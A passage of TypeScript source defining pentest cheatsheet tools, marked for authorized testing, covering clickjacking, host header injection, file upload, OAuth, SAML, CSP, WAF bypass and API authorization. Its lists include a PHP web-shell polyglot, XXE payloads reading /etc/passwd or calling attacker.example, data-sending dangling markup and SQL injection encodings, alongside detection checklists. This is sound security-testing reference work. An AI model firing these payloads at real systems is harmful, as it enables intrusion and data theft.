                        'Frame busting via CSP frame-ancestors is bypassed if the directive is absent',
                        'Use a nested iframe to defeat naive frame busting',
                        'Use a 204 response to keep the parent frame',
                        'Use window.open and then document.write',
                    ],
                },
                detection: {
                    title: 'Detection & Headers',
                    items: [
                        'Check X-Frame-Options: DENY or SAMEORIGIN',
                        'Check Content-Security-Policy: frame-ancestors',
                        'Check whether the page can be framed from a different origin',
                        'Check whether frame busting relies on JavaScript only',
                        'Check whether sensitive actions have confirmation steps',
                        'Test with the browser console: window.top !== window.self',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                overlay: 'Overlay',
                transparent: 'Transparent',
                double: 'Double Framing',
                bypass: 'Frame Busting Bypass',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('Clickjacking Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'Clickjacking' }),
    },

    // =================HOST HEADER INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'host-header-injection-cheatsheet',
        name: 'Host Header Injection Cheatsheet',
        description: 'Host header, forwarded header, password-reset and cache poisoning payloads (for authorized testing)',
        category: 'security',
        keywords: ['host', 'header', 'injection', 'forwarded', 'password-reset', 'cache', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Direct Host', value: 'direct' },
                    { label: 'Forwarded Headers', value: 'forwarded' },
                    { label: 'Absolute URI / Duplicate', value: 'absolute' },
                    { label: 'Password Reset', value: 'reset' },
                    { label: 'Cache Poisoning', value: 'cache' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                direct: {
                    title: 'Direct Host',
                    items: [
                        'Host: attacker.example',
                        'Host: attacker.example:443',
                        'Host: target.example@attacker.example',
                        'Host: target.example:443@attacker.example',
                        'Host: target.example.attacker.example',
                        'Host: attacker.example#target.example',
                        'Host: target.example%00.attacker.example',
                        'Host: target.example.',
                        'Host: target.example:443',
                        'Host: [::1]',
                    ],
                },
                forwarded: {
                    title: 'Forwarded Headers',
                    items: [
                        'X-Forwarded-Host: attacker.example',
                        'X-Forwarded-Server: attacker.example',
                        'X-Forwarded-For: attacker.example',
                        'X-Real-IP: attacker.example',
                        'X-Original-Host: attacker.example',
                        'X-Host: attacker.example',
                        'Forwarded: host=attacker.example',
                        'Forwarded: for=127.0.0.1;host=attacker.example;proto=https',
                        'X-Forwarded-Proto: https',
                        'X-Original-URL: /admin',
                        'X-Rewrite-URL: /admin',
                    ],
                },
                absolute: {
                    title: 'Absolute URI / Duplicate',
                    items: [
                        'GET https://attacker.example/ HTTP/1.1\nHost: target.example',
                        'GET / HTTP/1.1\nHost: target.example\nHost: attacker.example',
                        'GET / HTTP/1.1\nHost: target.example\nX-Forwarded-Host: attacker.example',
                        'CONNECT attacker.example:443 HTTP/1.1',
                        'OPTIONS * HTTP/1.1',
                    ],
                },
                reset: {
                    title: 'Password Reset',
                    items: [
                        'Host: attacker.example with a password reset request',
                        'X-Forwarded-Host: attacker.example with a password reset request',
                        'Reset link points to https://attacker.example/reset?token=...',
                        'Poison the reset cache with a forged Host',
                        'Test registration, invites and email verification links',
                    ],
                },
                cache: {
                    title: 'Cache Poisoning',
                    items: [
                        'X-Forwarded-Host: attacker.example with a cacheable response',
                        'Host: attacker.example on a cached redirect',
                        'Cache key does not include Host or X-Forwarded-Host',
                        'Poison a JavaScript or CSS URL with the forged host',
                        'Check CDN and reverse-proxy cache rules',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Compare absolute URLs in responses, emails and redirects',
                        'Check server-side host allowlists and canonical redirects',
                        'Check password reset, registration and invitation flows',
                        'Check cache keys for Host and forwarded headers',
                        'Check framework defaults for trusted hosts',
                        'Test with an out-of-band host and a unique canary',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                direct: 'Direct Host',
                forwarded: 'Forwarded Headers',
                absolute: 'Absolute URI / Duplicate',
                reset: 'Password Reset',
                cache: 'Cache Poisoning',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('Host Header Injection Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'Host Header Injection' }),
    },

    // =================FILE UPLOAD BYPASS=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'file-upload-bypass-cheatsheet',
        name: 'File Upload Bypass Cheatsheet',
        description: 'Extension, MIME, magic-byte, path and configuration bypasses for file uploads (for authorized testing)',
        category: 'security',
        keywords: ['file', 'upload', 'bypass', 'mime', 'extension', 'polyglot', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Extension', value: 'extension' },
                    { label: 'MIME / Content-Type', value: 'mime' },
                    { label: 'Magic Bytes / Polyglot', value: 'magic' },
                    { label: 'Filename / Path', value: 'path' },
                    { label: 'Config / Archive', value: 'config' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                extension: {
                    title: 'Extension Bypass',
                    items: [
                        'shell.php',
                        'shell.php3',
                        'shell.php4',
                        'shell.php5',
                        'shell.phtml',
                        'shell.phar',
                        'shell.pht',
                        'shell.phps',
                        'shell.pgif',
                        'shell.inc',
                        'shell.hphp',
                        'shell.ctp',
                        'shell.module',
                        'shell.php.jpg',
                        'shell.jpg.php',
                        'shell.php%00.jpg',
                        'shell.php.',
                        'shell.php::$DATA',
                        'shell.pHp',
                        'shell.phP',
                        'shell.php7',
                        'shell.php8',
                        'shell.shtml',
                        'shell.asa',
                        'shell.cer',
                        'shell.aspx',
                        'shell.ashx',
                        'shell.asmx',
                        'shell.jsp',
                        'shell.jspx',
                        'shell.jspf',
                        'shell.war',
                        'shell.rb',
                        'shell.py',
                        'shell.pl',
                        'shell.cgi',
                        'shell.sh',
                    ],
                },
                mime: {
                    title: 'MIME / Content-Type',
                    items: [
                        'Content-Type: image/jpeg',
                        'Content-Type: image/png',
                        'Content-Type: image/gif',
                        'Content-Type: text/plain',
                        'Content-Type: application/octet-stream',
                        'Content-Type: multipart/form-data',
                        'Content-Type: application/x-php',
                        'Content-Type: text/html',
                        'Content-Type: application/x-httpd-php',
                        'Content-Type: application/x-php; charset=utf-8',
                    ],
                },
                magic: {
                    title: 'Magic Bytes / Polyglot',
                    items: [
                        'GIF89a; <?php system($_GET["c"]); ?>',
                        '%PDF-1.4\n<?php system($_GET["c"]); ?>',
                        'FF D8 FF (JPEG SOI) followed by PHP',
                        'PK 03 04 (ZIP) with a PHP entry',
                        'BM (BMP) followed by PHP',
                        'RIFF....WEBP followed by PHP',
                        '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>',
                        '<html><body><script>alert(1)</script></body></html>',
                    ],
                },
                path: {
                    title: 'Filename / Path',
                    items: [
                        '../../shell.php',
                        '..%2f..%2fshell.php',
                        '..%252f..%252fshell.php',
                        '....//....//shell.php',
                        '..\\..\\shell.php',
                        '..%5c..%5cshell.php',
                        '%2e%2e%2f%2e%2e%2fshell.php',
                        'shell.php/.',
                        'shell.php%00.jpg',
                        'shell.php;.jpg',
                        'shell.php%20',
                        'shell.php.',
                        'uploads/../../shell.php',
                    ],
                },
                config: {
                    title: 'Config / Archive',
                    items: [
                        '.htaccess: AddType application/x-httpd-php .jpg',
                        '.htaccess: AddHandler application/x-httpd-php .jpg',
                        '.user.ini: auto_prepend_file=shell.jpg',
                        'web.config with a handler mapping for .jpg',
                        'phar:///tmp/archive.phar/file.txt',
                        'zip:///tmp/archive.zip#shell.php',
                        'Compress a PHP file inside a ZIP and upload the ZIP',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Check server-side extension allowlists, not blocklists',
                        'Check MIME validation against file content',
                        'Check magic-byte validation and image re-encoding',
                        'Check filename normalization and path containment',
                        'Check uploaded files are served from a non-executable origin',
                        'Check .htaccess, .user.ini and web.config uploads',
                        'Check archive extraction paths (zip slip)',
                        'Check image parsers for polyglot content',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                extension: 'Extension',
                mime: 'MIME / Content-Type',
                magic: 'Magic Bytes / Polyglot',
                path: 'Filename / Path',
                config: 'Config / Archive',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('File Upload Bypass Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'File Upload Bypass' }),
    },

    // =================OAUTH / OIDC=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'oauth-oidc-cheatsheet',
        name: 'OAuth / OIDC Cheatsheet',
        description: 'OAuth 2.0 and OpenID Connect misconfiguration payloads and checks (for authorized testing)',
        category: 'security',
        keywords: ['oauth', 'oidc', 'openid', 'redirect', 'pkce', 'jwt', 'token', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Redirect URI', value: 'redirect' },
                    { label: 'State / CSRF', value: 'state' },
                    { label: 'Token Leakage', value: 'token' },
                    { label: 'Grant Type Abuse', value: 'grant' },
                    { label: 'OIDC / JWT', value: 'oidc' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                redirect: {
                    title: 'Redirect URI Bypass',
                    items: [
                        'redirect_uri=https://attacker.example',
                        'redirect_uri=https://target.example.attacker.example',
                        'redirect_uri=https://attacker.example/target.example',
                        'redirect_uri=https://target.example@attacker.example',
                        'redirect_uri=https://target.example%2f@attacker.example',
                        'redirect_uri=https://target.example/callback/../../attacker',
                        'redirect_uri=https://target.example/callback?next=https://attacker.example',
                        'redirect_uri=https://target.example/callback#https://attacker.example',
                        'redirect_uri=https://target.example:443@attacker.example',
                        'redirect_uri=//attacker.example',
                        'redirect_uri=https://target.example%00.attacker.example',
                        'redirect_uri=https://target.example/callback%0d%0aLocation:%20https://attacker.example',
                    ],
                },
                state: {
                    title: 'State / CSRF',
                    items: [
                        'Remove the state parameter',
                        'Use a static state value',
                        'Reuse a state value across sessions',
                        'Use a state that is not tied to the session',
                        'Use response_mode=form_post without CSRF protection',
                        'Login CSRF: force the victim into the attacker account',
                        'Account linking CSRF with a forged code',
                    ],
                },
                token: {
                    title: 'Token Leakage',
                    items: [
                        'Implicit flow: response_type=token',
                        'Token exposed in the URL fragment',
                        'Token leaked through the Referer header',
                        'Token leaked in a redirect to an attacker origin',
                        'Token in a page that loads third-party scripts',
                        'Access token accepted from the query string',
                        'Refresh token rotation not enforced',
                    ],
                },
                grant: {
                    title: 'Grant Type Abuse',
                    items: [
                        'grant_type=password',
                        'grant_type=client_credentials',
                        'response_type=code token',
                        'PKCE downgrade: omit code_challenge',
                        'PKCE bypass: reuse code_verifier',
                        'Authorization code reuse',
                        'Client secret in the front end',
                        'Dynamic client registration abuse',
                    ],
                },
                oidc: {
                    title: 'OIDC / JWT',
                    items: [
                        'id_token with alg=none',
                        'alg confusion: HS256 signed with the public key',
                        'kid path traversal or injection',
                        'jku or x5u pointing to an attacker-controlled URL',
                        'iss not validated',
                        'aud not validated',
                        'nonce missing or not validated',
                        'at_hash missing',
                        'exp and iat not validated',
                        'Mixed up issuer and subject',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Check exact redirect URI matching, including scheme and port',
                        'Check state entropy and session binding',
                        'Check PKCE for public clients',
                        'Check token storage and lifetime',
                        'Check id_token signature, iss, aud, nonce and exp',
                        'Check authorization code single use',
                        'Check scope escalation and consent screens',
                        'Test with two accounts and a second client',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                redirect: 'Redirect URI',
                state: 'State / CSRF',
                token: 'Token Leakage',
                grant: 'Grant Type Abuse',
                oidc: 'OIDC / JWT',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('OAuth / OIDC Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'OAuth / OIDC' }),
    },

    // =================SAML INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'saml-injection-cheatsheet',
        name: 'SAML Injection Cheatsheet',
        description: 'SAML signature wrapping, XXE, assertion manipulation and replay checks (for authorized testing)',
        category: 'security',
        keywords: ['saml', 'sso', 'assertion', 'signature', 'xsw', 'xxe', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'XML Signature Wrapping', value: 'xsw' },
                    { label: 'XXE', value: 'xxe' },
                    { label: 'Assertion Manipulation', value: 'assertion' },
                    { label: 'Replay', value: 'replay' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                xsw: {
                    title: 'XML Signature Wrapping',
                    items: [
                        'Move the signed Assertion into an unsigned Assertion',
                        'Duplicate the Assertion ID and reference the signed copy',
                        'Wrap the signed Response inside a new Response',
                        'Change the Reference URI to a different Assertion ID',
                        'Add a second Assertion after the signed one',
                        'Use a comment to split the NameID',
                        'Change the Signature position in the document',
                        'Exploit a permissive XML parser with namespace confusion',
                    ],
                },
                xxe: {
                    title: 'XML External Entity',
                    items: [
                        '<!DOCTYPE saml:Assertion [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
                        '<!DOCTYPE saml:Assertion [<!ENTITY xxe SYSTEM "http://attacker.example/">]>',
                        '<!DOCTYPE saml:Assertion [<!ENTITY % xxe SYSTEM "http://attacker.example/dtd"> %xxe;]>',
                        'Use a parameter entity in the DOCTYPE',
                        'Use an external DTD with a nested entity',
                        'Test blind XXE with an out-of-band listener',
                    ],
                },
                assertion: {
                    title: 'Assertion Manipulation',
                    items: [
                        'Change NameID to admin@example.com',
                        'Change an AttributeValue to role=admin',
                        'Remove the Conditions element',
                        'Extend NotOnOrAfter',
                        'Change Audience to a different SP',
                        'Change Recipient or Destination',
                        'Remove InResponseTo',
                        'Remove the signature and re-sign with a self-signed key',
                        'Use an unsigned Assertion if the SP accepts it',
                        'Comment injection: admin<!---->@example.com',
                    ],
                },
                replay: {
                    title: 'Replay',
                    items: [
                        'Reuse a valid SAMLResponse',
                        'Replay after logout',
                        'Replay against a second SP',
                        'Use a response with a long NotOnOrAfter',
                        'Reuse the same assertion ID',
                        'Race the SP with two parallel submissions',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Decode SAMLResponse from base64 and inflate it',
                        'Check whether the signature covers the whole Response or only the Assertion',
                        'Check whether unsigned assertions are accepted',
                        'Check audience, recipient, destination and InResponseTo',
                        'Check NotBefore and NotOnOrAfter',
                        'Check replay protection and assertion ID caching',
                        'Check XML parser DTD and external entity settings',
                        'Use SAML Raider in Burp Suite',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                xsw: 'XML Signature Wrapping',
                xxe: 'XXE',
                assertion: 'Assertion Manipulation',
                replay: 'Replay',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('SAML Injection Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'SAML Injection' }),
    },

    // =================CSP BYPASS=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'csp-bypass-cheatsheet',
        name: 'CSP Bypass Cheatsheet',
        description: 'Content Security Policy bypass payloads and policy review checks (for authorized testing)',
        category: 'security',
        keywords: ['csp', 'content-security-policy', 'bypass', 'nonce', 'jsonp', 'xss', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Allowlist Bypass', value: 'allowlist' },
                    { label: 'JSONP / CDN', value: 'jsonp' },
                    { label: 'Nonce / Hash', value: 'nonce' },
                    { label: 'strict-dynamic', value: 'strict' },
                    { label: 'Base / Dangling Markup', value: 'dangling' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                allowlist: {
                    title: 'Allowlist Bypass',
                    items: [
                        "script-src 'self'",
                        "script-src 'self' https://cdn.example",
                        'script-src *',
                        'script-src data:',
                        'script-src blob:',
                        "script-src 'unsafe-inline'",
                        "script-src 'unsafe-eval'",
                        'script-src http:',
                        'object-src *',
                        'base-uri *',
                    ],
                },
                jsonp: {
                    title: 'JSONP / CDN',
                    items: [
                        '<script src="/api/jsonp?callback=alert(1)//"></script>',
                        '<script src="https://cdn.example/jsonp?callback=alert(1)//"></script>',
                        "<script src=\"https://cdn.example/angular.min.js\"></script><div ng-app>{{constructor.constructor('alert(1)')()}}</div>",
                        'AngularJS expression injection on an allowlisted CDN',
                        'JSONP endpoint on an allowlisted domain',
                        'User-uploaded JavaScript on an allowlisted CDN',
                        'Open redirect on an allowlisted domain to a script',
                        '<script src="https://allowlisted.example/redirect?url=https://attacker.example/x.js"></script>',
                    ],
                },
                nonce: {
                    title: 'Nonce / Hash',
                    items: [
                        "script-src 'nonce-abc123'",
                        'Reuse a nonce across responses',
                        'Predictable nonce',
                        'Nonce reflected in the page',
                        'Nonce in a cached response',
                        "style-src 'nonce-abc123' with CSS injection",
                    ],
                },
                strict: {
                    title: 'strict-dynamic',
                    items: [
                        "script-src 'strict-dynamic'",
                        "script-src 'strict-dynamic' 'nonce-abc123'",
                        'Inject a script through an allowlisted gadget',
                        'Use a trusted script to create a new script element',
                        'DOM clobbering to bypass strict-dynamic',
                        'Trusted Types not enforced',
                    ],
                },
                dangling: {
                    title: 'Base / Dangling Markup',
                    items: [
                        '<base href="https://attacker.example/">',
                        '<a href="https://attacker.example/?',
                        '<form action="https://attacker.example/">',
                        '<meta http-equiv="refresh" content="0;url=https://attacker.example/">',
                        'CSS injection with background-image:url(https://attacker.example/)',
                        'Dangling markup to exfiltrate a CSRF token',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Parse the Content-Security-Policy header',
                        "Check for 'unsafe-inline', 'unsafe-eval', * and data:",
                        'Check object-src, base-uri, form-action and frame-ancestors',
                        'Check nonce and hash generation',
                        'Check allowlisted domains for JSONP and user content',
                        'Use Google CSP Evaluator',
                        'Test with a harmless alert and a report-only policy',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                allowlist: 'Allowlist Bypass',
                jsonp: 'JSONP / CDN',
                nonce: 'Nonce / Hash',
                strict: 'strict-dynamic',
                dangling: 'Base / Dangling Markup',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('CSP Bypass Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'CSP Bypass' }),
    },

    // =================WAF / ENCODING BYPASS=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'waf-bypass-cheatsheet',
        name: 'WAF / Encoding Bypass Cheatsheet',
        description: 'WAF fingerprinting, encoding and parser-confusion bypass mutations (for authorized testing)',
        category: 'security',
        keywords: ['waf', 'bypass', 'encoding', 'obfuscation', 'filter', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Encoding', value: 'encoding' },
                    { label: 'Case & Whitespace', value: 'case' },
                    { label: 'Comments & Separators', value: 'comments' },
                    { label: 'Keyword Obfuscation', value: 'keywords' },
                    { label: 'Protocol / Parser', value: 'parser' },
                    { label: 'Detection', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                encoding: {
                    title: 'Encoding',
                    items: [
                        '%27%20OR%201=1--',
                        '%2527%2520OR%25201=1--',
                        '%u0027%u0020OR%u00201=1--',
                        '\\u0027 OR 1=1--',
                        '&#39; OR 1=1--',
                        '&apos; OR 1=1--',
                        '0x27204f5220313d312d2d',
                        'JTIgT1IgMT0xLS0=',
                        '%c0%a7 OR 1=1--',
                        '%e0%80%a7 OR 1=1--',
                        '%ef%bc%87 OR 1=1--',
                        '%uFF07 OR 1=1--',
                    ],
                },
                case: {
                    title: 'Case & Whitespace',
                    items: [
                        'SeLeCt',
                        'UNION SELECT',
                        'union/**/select',
                        'union%09select',
                        'union%0aselect',
                        'union%0dselect',
                        'union+select',
                        'union%20select',
                        'union%00select',
                        '`union` `select`',
                    ],
                },
                comments: {
                    title: 'Comments & Separators',
                    items: [
                        '/*!50000SELECT*/',
                        '/*!UNION*/',
                        'UN/**/ION',
                        'SEL/**/ECT',
                        '-- comment',
                        '# comment',
                        ';--',
                        '||',
                        '&&',
                        '/*!50000UNION*//*!50000SELECT*/',
                    ],
                },
                keywords: {
                    title: 'Keyword Obfuscation',
                    items: [
                        'CONCAT(0x41,0x42)',
                        'CHAR(65,66)',
                        '0x41424344',
                        'UNHEX(41424344)',
                        'CONCAT_WS(0x2c,user(),database())',
                        'GROUP_CONCAT(table_name)',
                        'INFORMATION_SCHEMA.TABLES',
                        'substring(database(),1,1)',
                        'ascii(substring(user(),1,1))',
                        'CASE WHEN 1=1 THEN 1 ELSE 0 END',
                    ],
                },
                parser: {
                    title: 'Protocol / Parser',
                    items: [
                        'Transfer-Encoding: chunked with a chunked body',
                        'Content-Type: application/x-www-form-urlencoded with JSON',
                        'Content-Type: multipart/form-data with a JSON part',
                        'HTTP parameter pollution: id=1&id=2',
                        'Path normalization: /admin/../admin',
                        'X-Original-URL: /admin',
                        'X-Rewrite-URL: /admin',
                        'HTTP/2 with a downgrade to HTTP/1.1',
                        'Duplicate Content-Length headers',
                        'Unicode normalization of a keyword',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Identify the WAF from headers and block pages',
                        'Compare baseline and bypass responses',
                        'Check status codes, body length and timing',
                        'Test one mutation at a time',
                        'Check rate limiting and IP blocking',
                        'Use wafw00f for fingerprinting',
                        'Use sqlmap --tamper for SQLi mutations',
                        'Keep requests within the authorized scope',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                encoding: 'Encoding',
                case: 'Case & Whitespace',
                comments: 'Comments & Separators',
                keywords: 'Keyword Obfuscation',
                parser: 'Protocol / Parser',
                detection: 'Detection',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('WAF / Encoding Bypass Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'WAF / Encoding Bypass' }),
    },

    // =================API BOLA / BFLA=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'api-bola-bfla-cheatsheet',
        name: 'API BOLA / BFLA Cheatsheet',
        description: 'Broken Object Level Authorization and Broken Function Level Authorization testing for APIs (for authorized testing)',
        category: 'security',
        keywords: ['api', 'bola', 'bfla', 'authorization', 'access-control', 'idor', 'role', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'BOLA — Object Level', value: 'bola' },
                    { label: 'BFLA — Function Level', value: 'bfla' },
                    { label: 'Object & Identifier Swaps', value: 'identifier' },
                    { label: 'Authorization Context', value: 'authz' },
                    { label: 'Testing Methodology', value: 'tests' },
                    { label: 'Detection & Checklist', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                bola: {
                    title: 'BOLA — Object Level Authorization',
                    items: [
                        'GET /api/users/123 → GET /api/users/124',
                        'GET /api/users/123 → GET /api/users/other@example.com',
                        'GET /api/users/123 → GET /api/users/1234',
                        'GET /api/users/123 → GET /api/users/*',
                        'GET /api/users/123 → GET /api/users/%',
                        'GET /api/users/123 → GET /api/users/_',
                        'GET /api/users/123 → GET /api/users/.',
                        'GET /api/users/123/settings → GET /api/users/124/settings',
                        'GET /api/users/123/documents/456 → swap document id 456',
                        'GET /api/orders/123/invoice → GET /api/orders/124/invoice',
                        'GET /api/accounts/123/transactions → GET /api/accounts/124/transactions',
                        'GET /api/shops/{shopName}/revenue_data.json with another shop name',
                        'DELETE /api/documents/456 with another user document id',
                        'PUT /api/users/123/profile with id=124 in the payload',
                        'Sequential integer ids, UUIDs, Mongo ObjectIds, emails, names, base64 ids',
                        'user_id=hacker_id&user_id=victim_id (parameter pollution)',
                        '{"id":19} → {"id":[19]}',
                        'Content-Type XML → JSON',
                        'GraphQL mutation deleteReports(reportKeys: ["<OTHER_DOCUMENT_ID>"])',
                    ],
                },
                bfla: {
                    title: 'BFLA — Function Level Authorization',
                    items: [
                        'GET /api/admin',
                        'GET /api/admins',
                        'GET /api/admin/v1/users/all',
                        'GET /api/admin/users',
                        'GET /api/users vs GET /api/admin/users',
                        'GET /api/v1/users/export_all',
                        'POST /api/admin',
                        'POST /api/admin/actions',
                        'POST /api/users/123 {"role":"admin"}',
                        'PUT /api/users/123',
                        'DELETE /api/users/123',
                        'PATCH /api/users/123',
                        'GET /api/invites/{invite_guid} → POST /api/invites/new',
                        'POST /api/invites/new {"email":"attacker@example.com","role":"admin"}',
                        'Change HTTP method GET → DELETE',
                        'Change HTTP method GET → POST',
                        'Change HTTP method POST → PUT',
                        'Regular user calls administrative endpoints',
                        'Group X calls function exposed only to group Y',
                        'Mass assignment: {"is_admin":true} or {"role":"admin"}',
                        'Anonymous access to endpoints that should require authentication',
                    ],
                },
                identifier: {
                    title: 'Object & Identifier Swaps',
                    items: [
                        'Swap id, user_id, account_id, doc_id, order_id, invoice_id',
                        'Swap org_id, tenant_id, workspace_id, team_id, project_id',
                        'Swap owner, parent_id, ref, token, session, api_key',
                        'Swap numeric ids: 123 → 124 → 125',
                        'Swap hex ids',
                        'Swap Unix epoch timestamps',
                        'Swap UUIDv1 / UUIDv4 ids',
                        'UUIDv1 timestamp-based ids are predictable',
                        'MongoDB ObjectId prediction from timestamp, machine id, pid, counter',
                        'Predictable ids from sha1(username) or md5(email)',
                        'Base64-encoded ids',
                        'id[]=1 id[]=2 array injection',
                        'id[key]=value nested injection',
                        'Replace scalar id with array, object, null, empty string',
                        'Sequential UUIDs or integers in listing endpoints',
                        'Different content types: JSON, XML, form, multipart',
                        'Different HTTP methods per object id',
                    ],
                },
                authz: {
                    title: 'Authorization Context',
                    items: [
                        'Anonymous vs authenticated user',
                        'User A vs user B (horizontal)',
                        'User vs admin (vertical)',
                        'Regular role vs group X / group Y',
                        'Tenant A vs tenant B',
                        'Organization owner vs member',
                        'Read vs create vs update vs delete permission',
                        'Object-level authorization per record',
                        'Function-level authorization per endpoint',
                        'Property-level authorization per field',
                        'Batch, bulk, export, search, print, download endpoints',
                        'GraphQL per-field and per-mutation authorization',
                        'JWT role claim tampering',
                        'JWT user id claim swap',
                        'Cached responses keyed without authorization',
                        'IDOR + mass assignment chains',
                        'Cross-tenant object references',
                        'Comparing session user id with client-supplied id is not enough',
                    ],
                },
                tests: {
                    title: 'Testing Methodology',
                    items: [
                        'Map every object reference in URL path, query string, headers and payload',
                        'Create two test accounts (A and B) plus an admin account',
                        'Capture account A request; replay unchanged as B; replay as anonymous',
                        'Replay A request with B session; check response body, status and downstream effects',
                        'Repeat across read, create, update, delete, bulk and export',
                        'Repeat across REST, GraphQL, batch, async jobs and webhooks',
                        'Check which roles or groups each endpoint should require',
                        'Review authorization checks in code for every function taking an object id',
                        'Enumerate hidden administrative endpoints; do not assume /admin prefix',
                        'Test Content-Type switches and HTTP method switches',
                        'Test parameter pollution with duplicate ids',
                        'Verify server-side authorization, not client-side hiding',
                        'Tools: Autorize, Authz, AuthMatrix (Burp)',
                        'Verify random unpredictable ids (UUIDs) but do not rely on obscurity',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Every API endpoint receiving an object id enforces object-level authorization',
                        'Authorization checks run per request, per record and per operation',
                        'User policies and hierarchy are checked; deny all by default',
                        'Administrative functions require admin role/group checks',
